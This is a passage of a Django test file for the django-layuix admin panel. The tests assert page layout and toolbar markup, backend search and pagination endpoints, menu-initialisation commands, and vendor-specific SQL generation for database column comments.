        self.assertIn('name: obj.data.name', source)
        self.assertIn('code: obj.data.code', source)
        self.assertIn("description: obj.data.description || ''", source)
        self.assertIn('sort: obj.data.sort || 0', source)
        self.assertIn('.dict-panel-left .dict-toolbar { flex-wrap: wrap; }', source)
        self.assertIn('.dict-toolbar .layui-form-select { width: 96px; flex: 0 0 96px; }', source)
        self.assertIn("field: 'status', title: t('dict.status')", source)
        self.assertIn("field: 'code', title: t('dict.code')", source)
        self.assertIn('.dict-panel-left .dict-table-host .layui-table-body { overflow-x: auto; }', source)
        self.assertNotIn('if (!d.status) title +=', source)
        self.assertNotIn('<div class="dict-code">', source)

        dictionary = Dictionary.objects.create(
            code='audit_toggle_dict', name='审计开关字典', status=False
        )
        force_login_with_token(self.client, self.admin)
        disabled = self.client.get('/admin/api/rbac/dictionaries/?status=0')
        self.assertIn(
            dictionary.pk,
            {row['id'] for row in disabled.json()['data']['list']},
        )
        response = self.client.put(
            '/admin/api/rbac/dictionaries/%s/' % dictionary.pk,
            {'status': True},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        enabled = self.client.get('/admin/api/rbac/dictionaries/?status=1')
        self.assertIn(
            dictionary.pk,
            {row['id'] for row in enabled.json()['data']['list']},
        )

    def test_search_pages_use_backend_filtering(self):
        from .models import Menu, PositionChangeRequest

        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'

        dept = (pages / 'dept.html').read_text(encoding='utf-8-sig')
        self.assertNotIn('function visibleRows()', dept)
        self.assertNotIn('fetchDepartments({\n            keyword:', dept)
        self.assertIn('function loadTableData() {\n        renderTable();', dept)

        menu = (pages / 'menu.html').read_text(encoding='utf-8-sig')
        self.assertNotIn('function filterMenuTree', menu)
        self.assertNotIn('filteredMenuRows()', menu)
        self.assertIn("menus/tree/?keyword=' + encodeURIComponent(search)", menu)
        self.assertIn('loadMenuTree(value)', menu)

        role = (pages / 'role.html').read_text(encoding='utf-8-sig')
        self.assertNotIn('function filterTree', role)
        self.assertIn('function menuTreeUrl(roleData, keyword)', role)
        self.assertIn('reloadPermissionTree(value)', role)

        constraints = (pages / 'constraints.html').read_text(encoding='utf-8-sig')
        self.assertNotIn("var keyword = String($('#permissionSearch').val()", constraints)
        self.assertIn('loadPermissions(function() { renderPermissionCheckboxes', constraints)

        change_page = (pages / 'position-change.html').read_text(encoding='utf-8-sig')
        for marker in (
            'resetChangesBtn', 'positionChangeKeyword', "event.key === 'Enter'",
        ):
            self.assertIn(marker, change_page)

        force_login_with_token(self.client, self.admin)
        parent = Menu.objects.create(name='审计后端搜索父级', menu_type=1)
        child = Menu.objects.create(
            name='审计后端搜索子级', parent=parent, menu_type=2,
            permission='audit:backend_search_child',
        )
        response = self.client.get(
            '/admin/api/rbac/menus/tree/', {'keyword': '审计后端搜索子级'}
        )
        self.assertEqual(response.status_code, 200)
        names = []
        def walk(nodes):
            for node in nodes or []:
                names.append(node['name'])
                walk(node.get('children'))
        walk(response.json()['data'])
        self.assertIn(child.name, names)
        self.assertIn(parent.name, names)

        change = PositionChangeRequest.objects.create(
            user=self.admin,
            target_position_name='审计后端搜索岗位',
            reason='审计关键词过滤',
            status=0,
        )
        response = self.client.get(
            '/admin/api/rbac/position-changes/list/',
            {'keyword': '审计关键词过滤', 'page': 1, 'page_size': 1},
        )
        self.assertEqual(response.status_code, 200)
        payload = response.json()['data']
        self.assertEqual(payload['page'], 1)
        self.assertEqual(payload['page_size'], 1)
        self.assertGreaterEqual(payload['total'], 1)
        self.assertLessEqual(len(payload['list']), 1)
        self.assertIn(change.pk, {row['id'] for row in payload['list']})

    def test_search_toolbar_button_order_and_no_duplicate_refresh(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        order_rules = {
            'user.html': ('searchBtn', 'toolbarAddBtn', 'batchDeleteBtn', 'resetBtn'),
            'role.html': ('roleQuery', 'roleAddBtn', 'roleBatchDeleteBtn', 'roleReset'),
            'config.html': ('configQuery', 'configAddBtn', 'configReset'),
            'ai-capabilities.html': ('searchBtn', 'addAiConfigBtn', 'resetBtn'),
            'server.html': ('searchServerBtn', 'addServerBtn', 'resetServerBtn'),
            'menu.html': ('menuTableSearchBtn', 'addMenuTopBtn', 'menuTableResetBtn'),
            'dept.html': ('searchDeptBtn', 'addDeptBtn', 'resetDeptBtn'),
            'position.html': (
                'positionKeyword', 'positionStatus', 'searchPositionBtn',
                'addPositionBtn', 'resetPositionBtn',
            ),
            'member-level.html': ('searchLevelBtn', 'addLevelBtn', 'resetLevelBtn'),
            'job-level.html': ('searchJobLevelBtn', 'addJobLevelBtn', 'resetJobLevelBtn'),
            'dict.html': (
                'searchDictBtn', 'addDictBtn', 'resetDictBtn',
                'searchItemBtn', 'addItemBtn', 'resetItemBtn',
            ),
            'region.html': ('searchRegionBtn', 'addRegionBtn', 'resetRegionBtn'),
            'permission.html': ('searchPermissionBtn', 'createButtonPermissionBtn', 'resetPermissionBtn'),
            'position-change.html': (
                'positionChangeKeyword', 'searchChangesBtn',
                'createChangeBtn', 'resetChangesBtn',
            ),
        }
        for page_name, button_ids in order_rules.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            positions = [source.find('id="%s"' % button_id) for button_id in button_ids]
            self.assertTrue(all(pos >= 0 for pos in positions), page_name)
            self.assertEqual(positions, sorted(positions), page_name)

        for page_name in (
            'ai-capabilities.html', 'config.html', 'menu.html',
            'position-change.html', 'role.html', 'server.html', 'user.html',
        ):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertNotIn('lay-event="refresh"', source, page_name)
            self.assertNotIn('common.refresh', source, page_name)
            self.assertNotIn('refreshChangesBtn', source, page_name)

    def test_table_reload_keeps_standard_pagination_layout(self):
        """表格重载必须保留全局分页布局，不能让“共 X 条”掉到跳转之后。"""
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        for page_name in ('config.html', 'role.html', 'server.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertNotIn('page: {curr: 1}', source, page_name)
            self.assertNotIn('page:{curr:1}', source, page_name)
            self.assertNotIn('page:true,limit:20', source, page_name)
            self.assertIn('LayuiUI.standardPage(', source, page_name)
        config = (pages / 'config.html').read_text(encoding='utf-8-sig')
        self.assertIn("page: LayuiUI.standardPage({curr: 1})", config)

    def test_data_pages_use_shared_toolbar_action_group(self):
        """岗位/职级/会员等级/部门/地区统一复用可换行工具栏动作组。"""
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        css = (root / 'django_layuix/static/layui/css/data-admin.css').read_text(
            encoding='utf-8-sig'
        )
        js = (root / 'django_layuix/static/layui/js/data-admin.js').read_text(
            encoding='utf-8'
        )
        rules = {
            'position.html': 'positions',
            'job-level.html': 'job_levels',
            'member-level.html': 'member_levels',
            'dept.html': 'departments',
            'region.html': 'regions',
        }
        for page_name, resource in rules.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('class="data-toolbar-actions search-actions"', source, page_name)
            self.assertIn('data-toolbar-actions="%s"' % resource, source, page_name)
            self.assertNotIn('toolbar: DataAdmin.tableToolbar(', source, page_name)
            self.assertIn('DataAdmin.bindTableToolbar(', source, page_name)
        self.assertIn('function toolbarActionButtons(resource)', js)
        for action in (
            'data-import', 'data-export', 'data-enable', 'data-disable', 'data-delete',
        ):
            self.assertIn('data-data-action="%s"' % action, js)
        self.assertIn('layui-btn-danger', js)
        self.assertIn('.data-toolbar-actions [data-toolbar-actions] { display: contents; }', css)
        self.assertIn('function handleToolbarAction(', js)
        self.assertIn("jq(document).off('click' + namespace)", js)

    def test_workbench_pages_use_single_card_tab_shell(self):
        """运维与 AI 工作台复用单卡片 Tab 外壳，避免嵌套卡片边框。"""
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        for page_name in ('server.html', 'ai-capabilities.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('app-workbench', source, page_name)
        self.assertIn('.app-workbench .layui-tab {', css)
        self.assertIn('box-shadow: none;', css)

    def test_ops_add_buttons_use_common_add_label(self):
        """定时任务与凭据的新增按钮统一显示“新增”。"""
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html').read_text(
            encoding='utf-8-sig'
        )
        for button_id in ('addSchedBtn', 'addCredBtn'):
            button = next(
                line for line in source.splitlines() if 'id="%s"' % button_id in line
            )
            self.assertIn("{{ t('common.add') }}", button, button_id)
            self.assertNotIn('新增定时任务', button, button_id)
            self.assertNotIn('新增凭据', button, button_id)

    def test_list_pages_use_unified_search_toolbar_groups(self):
        """列表搜索区统一使用 search-fields/search-actions 两组结构。"""
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        with_keyword = (
            'user.html', 'role.html', 'config.html', 'permission.html',
            'ai-capabilities.html', 'server.html', 'dept.html', 'job-level.html',
            'member-level.html', 'position.html', 'region.html', 'log.html',
            'dict.html', 'menu.html', 'log-analysis.html', 'position-change.html',
            'token.html', 'message.html',
        )
        all_pages = with_keyword + ('batch-task.html',)
        for page_name in with_keyword:
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('search-fields', source, page_name)
        for page_name in all_pages:
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('search-actions', source, page_name)
            action_block = re.search(
                r'class="[^"]*search-actions[^"]*"[^>]*>(.*?)</div>',
                source,
                re.S,
            )
            self.assertIsNotNone(action_block, page_name)
            self.assertNotIn('<select', action_block.group(1), page_name)
        self.assertIn('.page-container .search-fields', css)
        self.assertIn('.page-container .search-actions', css)
        self.assertIn('justify-content: flex-end;', css)
        self.assertIn(
            '/* 统一搜索工具栏：条件靠左、按钮靠右；放得下同一行，放不下时按钮组整行右对齐 */',
            css,
        )

    def test_workbench_and_permission_toolbars_share_action_group(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        server = (pages / 'server.html').read_text(encoding='utf-8-sig')
        permission = (pages / 'permission.html').read_text(encoding='utf-8-sig')
        self.assertEqual(server.count('class="data-toolbar-actions search-actions"'), 4)
        self.assertIn('class="data-toolbar-actions search-actions"', permission)
        self.assertIn('class="search-fields"', server)
        self.assertIn('class="search-fields"', permission)

    def test_list_tables_show_returned_time_fields(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        rules = {
            'user.html': ('last_login',),
            'role.html': ('create_time', 'update_time'),
            'menu.html': ('create_time', 'update_time'),
            'permission.html': ('update_time',),
            'dept.html': ('create_time', 'update_time'),
            'position.html': ('create_time', 'update_time'),
            'region.html': ('create_time', 'update_time'),
            'member-level.html': ('create_time', 'update_time'),
            'job-level.html': ('create_time', 'update_time'),
            'dict.html': ('create_time', 'update_time'),
            'position-change.html': ('create_time',),
            'log.html': ('create_time',),
            'config.html': ('create_time', 'update_time'),
            'server.html': ('create_time', 'update_time'),
            'ai-capabilities.html': ('create_time', 'update_time'),
        }
        for page_name, fields in rules.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            for field in fields:
                self.assertIn("field: '%s'" % field, source, page_name)
            for line in source.splitlines():
                if any("field: '%s'" % f in line for f in ('create_time', 'update_time', 'last_login')):
                    self.assertIn('width: 180', line, '%s: %s' % (page_name, line.strip()))

        for page_name in ('role.html', 'config.html', 'log.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertEqual(source.count("field: 'create_time'"), 1, page_name)

        menu = (pages / 'menu.html').read_text(encoding='utf-8-sig')
        self.assertIn('create_time: item.create_time', menu)
        self.assertIn('update_time: item.update_time', menu)

        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        for label in (
            "'common.createTime': '创建时间'",
            "'common.updateTime': '更新时间'",
            "'common.lastLogin': '登录时间'",
            "'common.createTime': 'Created At'",
            "'common.updateTime': 'Updated At'",
            "'common.lastLogin': 'Last Login'",
        ):
            self.assertIn(label, i18n)

    def test_server_and_ai_config_list_return_time_fields(self):
        from django_layuix.ops.models import AIModelConfig, Server

        force_login_with_token(self.client, self.admin)
        Server.objects.create(
            name='时间字段探测服务器', host='127.0.0.99', port=22,
            username='root', description='api time probe',
        )
        AIModelConfig.objects.create(
            name='时间字段探测配置', model='probe-model', api_key='sk-probe',
            base_url='https://example.invalid/v1/', provider='custom',
        )

        response = self.client.get(
            '/admin/api/ops/servers/?page=1&page_size=50&keyword=时间字段探测服务器'
        )
        self.assertEqual(response.status_code, 200)
        rows = response.json()['data']['list']
        self.assertTrue(rows)
        self.assertIn('create_time', rows[0])
        self.assertIn('update_time', rows[0])

        response = self.client.get(
            '/admin/api/ai/config/list/?page=1&page_size=50&keyword=时间字段探测配置'
        )
        self.assertEqual(response.status_code, 200)
        rows = response.json()['data']['list']
        self.assertTrue(rows)
        self.assertIn('create_time', rows[0])
        self.assertIn('update_time', rows[0])

    def test_position_history_export_controls_match_height(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/user.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn(
            'id="positionHistoryExportFormat" class="layui-select" style="width:100px;height:36px;"',
            source,
        )
        self.assertIn(
            'id="exportPositionHistoryBtn" style="height:36px;line-height:34px;padding:0 14px;"',
            source,
        )
        self.assertNotIn(
            'class="layui-btn layui-btn-sm layui-btn-primary" id="exportPositionHistoryBtn"',
            source,
        )

    def test_menu_table_height_keeps_scrollbars_visible(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("elem: '#menuTable'", source)
        self.assertIn("var tableHeight = LayuiUI.containerTableHeight('.menu-table-scroll')", source)
        self.assertIn('height: tableHeight', source)
        self.assertNotIn("'full-", source)

    def test_menu_tree_toolbar_stays_on_one_line(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        for token in (
            '.menu-tree-toolbar { display: flex; flex-wrap: nowrap;',
            '.menu-tree-toolbar .search-fields { flex: 1 1 auto; min-width: 0; flex-wrap: nowrap; }',
            '.menu-tree-toolbar .search-actions { flex: 0 0 auto; margin-left: 0; flex-wrap: nowrap; gap: 4px; }',
            '.menu-tree-toolbar .layui-btn { flex: 0 0 auto; width: 30px; height: 30px;',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)

    def test_init_menu_registers_v111_features(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('def _ensure_111_menus(self):', source)
        self.assertIn('self._ensure_111_menus()', source)
        for name in ('调岗审批', '职级管理', '访问令牌'):
            self.assertIn("'%s'" % name, source)
        for code in (
            'position_change:view', 'job_level:view', 'token:view',
            'position_change:add', 'job_level:add', 'token:delete',
        ):
            self.assertIn("'%s'" % code, source)

    def test_init_menu_registers_v140_organization_group(self):
        from io import StringIO
        from .management.commands.init_menu import Command
        from .models import Menu

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('def _ensure_140_menus(self, force=False):', source)
        self.assertIn('self._ensure_140_menus(force=force)', source)
        for name in ('组织人事', '部门管理', '岗位管理', '职级管理', '调岗审批'):
            self.assertIn("'%s'" % name, source)

        permission = Menu.objects.create(name='权限管理', menu_type=1, sort=1)
        Menu.objects.create(name='组织人事', menu_type=1, sort=9)
        Menu.objects.create(name='组织人事', menu_type=1, sort=10)
        change = Menu.objects.create(
            name='调岗审批', parent=permission, menu_type=2, sort=4,
        )
        job = Menu.objects.create(
            name='职级管理', parent=permission, menu_type=2, sort=5,
        )
        command = Command()
        command.stdout = StringIO()
        command._ensure_140_menus()
        change.refresh_from_db()
        job.refresh_from_db()
        org = Menu.objects.filter(name='组织人事').order_by('id').first()
        self.assertEqual(change.parent_id, org.pk)
        self.assertEqual(job.parent_id, org.pk)
        self.assertEqual(org.sort, 2)

    def test_position_change_page_layout_is_optimized(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/position-change.html').read_text(
            encoding='utf-8-sig'
        )
        for marker in (
            'pc-flow-card', 'pc-flow-steps', 'position-change-search-form',
            'search-fields', 'search-actions', 'pc-table-head', 'positionChangeCount',
            'pc-form-grid', 'positionChangeReasonTpl',
            'positionChangeApproverTpl', "field: 'creator_name'",
            "field: 'approver_username'",
            'id="statusFilter"', 'id="searchChangesBtn"',
            'id="createChangeBtn"', 'data-permission="position_change:add"',
            ">{{ t('common.add') }}</button>",
            'title="{{ escapeHtml(display) }}"', '{{ escapeHtml(account) }}',
            '{{# var display = d.approver_display || account; }}',
            'safeAttachmentUrl(d.attachments[i].url)',
            'rel="noopener noreferrer"',
        ):
            self.assertIn(marker, page)
        for marker in (
            'pc-eyebrow', 'pc-subtitle', 'pc-flow-note', 'pc-status-tabs',
            'pc-status-select-wrap', 'syncStatusTab',
            "title: t('positionChange.applicant')",
            '<h1 data-i18n="positionChange.title">调岗审批</h1>',
            'title="{{ account }}"',
            'data-dialog-cancel', 'lay-submit lay-filter="positionChangeSubmit"',
        ):
            self.assertNotIn(marker, page)
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        for key in (
            'positionChange.flowTitle', 'positionChange.flowSubmit',
            'positionChange.flowApprove', 'positionChange.flowArchive',
            'positionChange.creator',
            'positionChange.recordList', 'positionChange.recordHint',
            'positionChange.totalRecords',
        ):
            self.assertIn("'%s'" % key, i18n)

    def test_toolbar_buttons_and_page_headers_follow_design_tokens(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        expected = {
            'user.html': {
                'searchBtn': 'search', 'toolbarAddBtn': 'add',
                'batchDeleteBtn': 'danger', 'resetBtn': 'reset',
            },
            'server.html': {
                'searchServerBtn': 'search', 'addServerBtn': 'add',
                'resetServerBtn': 'reset',
            },
            'position-change.html': {
                'searchChangesBtn': 'search', 'createChangeBtn': 'add',
                'resetChangesBtn': 'reset',
            },
        }
        for page_name, actions in expected.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            for button_id, action in actions.items():
                self.assertIn(
                    'id="%s" data-ui-action="%s"' % (button_id, action),
                    source,
                    page_name,
                )
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        for action in ('search', 'add', 'reset', 'danger'):
            self.assertIn('[data-ui-action="%s"]' % action, css)
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            self.assertNotIn('pc-eyebrow', source, page.name)
            self.assertNotIn('pc-subtitle', source, page.name)
            self.assertNotRegex(source, r'<h1\b', page.name)
            self.assertNotRegex(source, r'<div>\s*</div>', page.name)

    def test_new_auth_tables_have_collectable_comments(self):
        from django_layuix.management.commands.sync_db_comments import (
            collect_model_comments,
        )

        rows = {
            row[0]: row
            for row in collect_model_comments(app_labels=['django_layuix_rbac'])
        }
        signing = rows['sys_oidc_signing_key']
        self.assertEqual(signing[1], 'OIDC 签名密钥')
        self.assertIn(
            'JWKS 与 id_token 头部使用的密钥标识',
            [column[1] for column in signing[2]],
        )
        device = rows['sys_oauth2_device_code']
        self.assertEqual(device[1], 'OAuth2 设备码')
        self.assertIn(
            '用户在验证页面输入并确认的短码',
            [column[1] for column in device[2]],
        )
        user = rows['sys_user']
        self.assertIn(
            '当前用户自定义 CSS 变量 JSON，键为白名单变量名，值为颜色字符串',
            [column[1] for column in user[2]],
        )

    def test_mysql_json_column_omits_default_in_comment_sql(self):
        from django_layuix.management.commands.sync_db_comments import (
            _mysql_modify_comment_sql,
        )

        # MySQL 8.0.16 information_schema 对 JSON 默认值返回带字符集引导符的转义字面量。
        sql = _mysql_modify_comment_sql(
            'sys_user', 'custom_theme', '自定义主题变量', {
                'column_type': 'json', 'nullable': False,
                'default': "_utf8mb4\\'{}\\'", 'extra': 'DEFAULT_GENERATED',
                'charset': None, 'collation': None,
            },
        )
        self.assertNotIn('DEFAULT', sql)
        self.assertNotIn('_utf8mb4', sql)
        self.assertIn('json NOT NULL COMMENT', sql)
        self.assertIn("COMMENT '自定义主题变量'", sql)

    def test_sync_db_comments_existence_filter_and_sqlite_newline(self):
        from django.db import connection
        from django_layuix.management.commands.sync_db_comments import (
            _filter_existing_comment_rows, build_sqlite_document,
        )

        with connection.cursor() as cursor:
            tables = {str(name).upper() for name in connection.introspection.table_names(cursor)}
        self.assertIn('SYS_USER', tables)

        rows = [
            ('sys_user', '用户管理', [
                ('custom_theme', '自定义主题变量'),
                ('not_exist_col', '不存在字段'),
            ]),
            ('not_exist_table', '不存在表', [('id', '主键')]),
        ]
        kept, skipped = _filter_existing_comment_rows(rows)
        self.assertEqual(skipped, 1)
        self.assertEqual(len(kept), 1)
        self.assertEqual(kept[0][0], 'sys_user')
        self.assertEqual([column[0] for column in kept[0][2]], ['custom_theme'])

        document = build_sqlite_document([('t', '表', [('f', 'a|b\nc', 'text', True)])])
        self.assertIn('a\\|b c', document)

    def test_sync_db_comments_generates_vendor_specific_sql(self):
        from io import StringIO
        from django.core.management import call_command
        from django_layuix.management.commands.sync_db_comments import (
            _mysql_modify_comment_sql, build_sqlite_document, build_statements,
            collect_model_comments,
        )
        from .models import Menu

        rows = [(
            'sys_menu', '菜单',
            [('name', '菜单名称', 'varchar(50)', False)],
        )]
        postgres = build_statements(rows, 'postgresql')
        self.assertIn('COMMENT ON TABLE "sys_menu" IS \'菜单\';', postgres)
        self.assertIn('COMMENT ON COLUMN "sys_menu"."name" IS \'菜单名称\';', postgres)

        mysql = build_statements(rows, 'mysql')
        self.assertIn('ALTER TABLE `sys_menu` COMMENT = \'菜单\';', mysql)
        self.assertIn('MODIFY COLUMN `name` varchar(50) NOT NULL COMMENT \'菜单名称\'', mysql[1])

        mysql_definition = _mysql_modify_comment_sql(
            'sys_menu', 'name', '菜单名称', {
                'column_type': 'varchar(50)', 'nullable': False,
                'default': None, 'extra': '',
                'charset': 'utf8mb4', 'collation': 'utf8mb4_unicode_ci',
            },
        )
        self.assertIn('CHARACTER SET utf8mb4', mysql_definition)
        self.assertIn('COLLATE utf8mb4_unicode_ci', mysql_definition)
        self.assertIn("COMMENT '菜单名称'", mysql_definition)
        mysql_id = _mysql_modify_comment_sql(
            'sys_menu', 'id', '主键', {
                'column_type': 'int', 'nullable': False,
                'default': None, 'extra': 'auto_increment',
                'charset': None, 'collation': None,
            },
        )
        self.assertIn('AUTO_INCREMENT', mysql_id)

        oracle = build_statements(rows, 'oracle')
        self.assertIn('COMMENT ON TABLE "SYS_MENU" IS \'菜单\';', oracle)

        sqlite_doc = build_sqlite_document(rows)
        self.assertIn('SQLite 不支持原生表/字段注释', sqlite_doc)
        self.assertIn('| `name` | 菜单名称 |', sqlite_doc)

        meta = Menu._meta
        name_field = meta.get_field('name')
        old_table_comment = getattr(meta, 'db_table_comment', '')
        old_field_comment = getattr(name_field, 'db_comment', '')
        try:
            meta.db_table_comment = '菜单表-原生'
            name_field.db_comment = '菜单名称-原生'
            native_rows = collect_model_comments(app_labels=['django_layuix_rbac'])
            native_menu = next(row for row in native_rows if row[0] == 'sys_menu')
            self.assertEqual(native_menu[1], '菜单表-原生')
            self.assertIn(
                '菜单名称-原生', [column[1] for column in native_menu[2]]
            )
        finally:
            meta.db_table_comment = old_table_comment
            name_field.db_comment = old_field_comment

        all_rows = collect_model_comments(app_labels=['django_layuix_rbac'])
        auto_row = next(row for row in all_rows if row[0] == 'sys_role_menus')
        self.assertEqual(auto_row[1], '角色-菜单关联')
        self.assertIn('角色ID', [column[1] for column in auto_row[2]])
        without_auto = collect_model_comments(
            app_labels=['django_layuix_rbac'], include_auto_created=False,
        )
        self.assertFalse(any(row[0] == 'sys_role_menus' for row in without_auto))

        from django.db import connection

        output = StringIO()
        call_command('sync_db_comments', app_labels=['django_layuix_rbac'], stdout=output)
        text = output.getvalue()
        if connection.vendor == 'sqlite':
            self.assertIn('数据库中文注释对照表', text)
        else:
            self.assertIn('-- Generated by django-layuix sync_db_comments', text)
            self.assertIn('COMMENT', text)
        self.assertIn('sys_role_menus', text)

    def test_builtin_menu_json_is_documented_and_json_only(self):
        import tempfile
        from pathlib import Path

        from django_layuix.rbac.menu_declarative import load_declarative_menus

        root = Path(__file__).resolve().parents[2]
        menu_file = root / 'example/menus.json'
        data = load_declarative_menus(menu_file)
        menu_names = {item[0] for item in data['menus']}
        self.assertIn('系统管理', menu_names)
        self.assertIn('批量任务', menu_names)
        self.assertNotIn('商品分类', menu_names)
        self.assertNotIn('示例订单', menu_names)

        permissions = {item[2] for item in data['buttons']}
        self.assertIn('menu:add', permissions)
        self.assertFalse(any(
            permission.startswith(('category:', 'product:', 'order:', 'demo:'))
            for permission in permissions
        ))

        with tempfile.TemporaryDirectory() as tmp_dir:
            yaml_file = Path(tmp_dir) / 'menus.yaml'
            yaml_file.write_text('menus: []\n', encoding='utf-8')
            with self.assertRaises(ValueError):
                load_declarative_menus(yaml_file)

        readme = (root / 'README.md').read_text(encoding='utf-8-sig')
        self.assertIn('JSON 声明菜单', readme)
        self.assertIn('example/menus.json', readme)
        self.assertNotIn('menus.yaml', readme)
        guide = (root / 'docs/MENU_EXTENSION_GUIDE.md').read_text(encoding='utf-8-sig')
        self.assertIn('load_declarative_menus', guide)
        self.assertIn('register_menus(menus_data=data[\'menus\'], buttons_data=data[\'buttons\'])', guide)
        self.assertNotIn('PyYAML', guide)
        self.assertFalse((root / 'example/declarative_menus.yaml').exists())
        self.assertFalse((root / 'example/declarative_menus.json').exists())

    def test_v112_candidate_features_are_available(self):
        import json
        import tempfile
        from pathlib import Path

        from django.db.models import Q
        from django_layuix.i18n_registry import (
            clear_plugin_messages, get_plugin_messages, register_plugin_messages,
        )
        from django_layuix.rbac import abac
        from django_layuix.rbac.menu_declarative import (
            load_declarative_menus, register_declarative_menus,
        )

        clear_plugin_messages()
        register_plugin_messages('demo', 'zh-hans', {'title': '插件中心'})
        register_plugin_messages('demo', 'zh-hans', {'subtitle': '示例'})
        self.assertEqual(
            get_plugin_messages('zh-hans')['demo'],
            {'title': '插件中心', 'subtitle': '示例'},
        )
        clear_plugin_messages('demo')

        declaration = {
            'menus': [{
                'name': '插件中心', 'menu_type': 1, 'sort': 1,
                'children': [{'name': '插件依赖', 'path': '/ops/plugin-dependencies'}],
            }],
            'buttons': [],
            'messages': {'zh-hans': {'plugin.title': '插件中心'}},
        }
        with tempfile.TemporaryDirectory() as tmp_dir:
            path = Path(tmp_dir) / 'menus.json'
            path.write_text(json.dumps(declaration), encoding='utf-8')
            loaded = load_declarative_menus(path)
            self.assertEqual(len(loaded['menus']), 2)
            dry_run = register_declarative_menus(str(path), dry_run=True)
            self.assertEqual(dry_run, loaded)

        q = abac.expression_to_q("resource.status == 'enabled'")
        self.assertIsInstance(q, Q)
        result = abac.simulate_policy(
            "resource.owner_id == user.id",
            {'user': {'id': 7}, 'resource': {'owner_id': 7}},
        )
        self.assertTrue(result['allowed'])
        self.assertGreaterEqual(len(abac.get_abac_hit_log()), 1)
        abac.clear_abac_hit_log()
        self.assertGreaterEqual(len(abac.load_abac_templates()), 5)

        root = Path(__file__).resolve().parents[2]
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('LayuiUI.batchProgress = function', common_js)
        self.assertIn("'/static/layui/pages/plugin-dependencies.html': 'plugin:view'", common_js)
        self.assertIn(
            "menu.path = '/ops/plugin-dependencies'",
            (root / 'django_layuix/rbac/management/commands/init_menu.py').read_text(
                encoding='utf-8-sig'
            ),
        )

    def test_init_menu_force_merges_duplicate_buttons(self):
        from io import StringIO
        from .management.commands.init_menu import Command
        from .models import Menu, Role

        org = Menu.objects.create(name='组织人事', menu_type=1, sort=2)
        parent = Menu.objects.create(name='调岗审批', parent=org, menu_type=2, sort=4)
        role = Role.objects.create(name='重复菜单角色', code='dup_menu_role')
        canonical = Menu.objects.create(
            name='新建调岗申请', parent=parent, menu_type=3,
            permission='position_change:add', sort=1,
        )
        duplicate = Menu.objects.create(
            name='新建调岗申请', parent=parent, menu_type=3,
            permission='position_change:add', sort=1,
        )
        role.menus.add(duplicate)
        child = Menu.objects.create(name='重复子按钮', parent=duplicate, menu_type=3)

        command = Command()
        command.stdout = StringIO()
        command._init_menus(force=True)

        remaining = Menu.objects.filter(name='新建调岗申请', parent=parent).order_by('id')
        self.assertEqual(remaining.count(), 1)
        self.assertEqual(remaining.first().pk, canonical.pk)
        self.assertTrue(role.menus.filter(pk=canonical.pk).exists())
        child.refresh_from_db()
        self.assertEqual(child.parent_id, canonical.pk)

    def test_init_menu_keeps_token_and_plugin_pages_visible(self):
        from io import StringIO
        from .management.commands.init_menu import Command
        from .models import Menu

        permission = Menu.objects.create(name='权限管理', menu_type=1, sort=1)
        system = Menu.objects.create(name='系统管理', menu_type=1, sort=3)
        profile = Menu.objects.create(name='个人中心', parent=system, menu_type=2, sort=1)
        ops = Menu.objects.create(name='运维管理', menu_type=1, sort=4)
        token = Menu.objects.create(
            name='访问令牌', parent=profile, menu_type=2, sort=2,
            path='/static/layui/pages/token.html', permission='token:view',
        )
        plugin = Menu.objects.create(
            name='插件依赖', parent=ops, menu_type=2, sort=3,
